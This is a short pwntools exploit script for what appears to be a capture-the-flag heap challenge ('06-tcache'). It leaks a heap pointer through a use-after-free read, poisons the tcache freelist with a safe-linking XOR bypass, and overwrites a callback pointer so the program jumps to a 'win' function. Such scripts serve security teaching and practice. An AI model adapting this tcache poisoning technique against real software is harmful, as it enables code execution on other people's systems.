from pwn import*
p=process('../chals/06-tcache/chal')
elf=ELF('../chals/06-tcache/chal')
callback=elf.symbols['callback']
win=elf.symbols['win']
target=(callback-1) & ~0xf
def add(size,idx,data):
    p.sendlineafter(b'6 show\n',b'1')
    p.sendlineafter(b'size:',hex(size)[2:].encode())
    p.sendlineafter(b'idx:',str(idx).encode())
    p.sendlineafter(b'content:',data)
def free(idx):
    p.sendlineafter(b'6 show\n',b'2')
    p.sendlineafter(b'idx:',str(idx).encode())
def edit(idx,data):
    p.sendlineafter(b'6 show\n',b'3')
    p.sendlineafter(b'idx:',str(idx).encode())
    p.sendlineafter(b'content:',data)
def show(idx):
    p.sendlineafter(b'6 show\n',b'6')
    p.sendlineafter(b'idx:',str(idx).encode())
    return p.recvuntil(b'1 add\n')[:-6]
def trigger():
    p.sendlineafter(b'6 show\n',b'4')
add(0x20,0,b'aaa')
add(0x20,1,b'aaa')
free(0)
leak=show(0)
heap_shift=u64(leak.ljust(8,b'\x00'))
free(1)
edit(1,p64(target^heap_shift))
add(0x20,2,b'xxx')
add(0x20,3,b'A'*(callback-target)+p64(win)[:3])
trigger()
p.interactive()
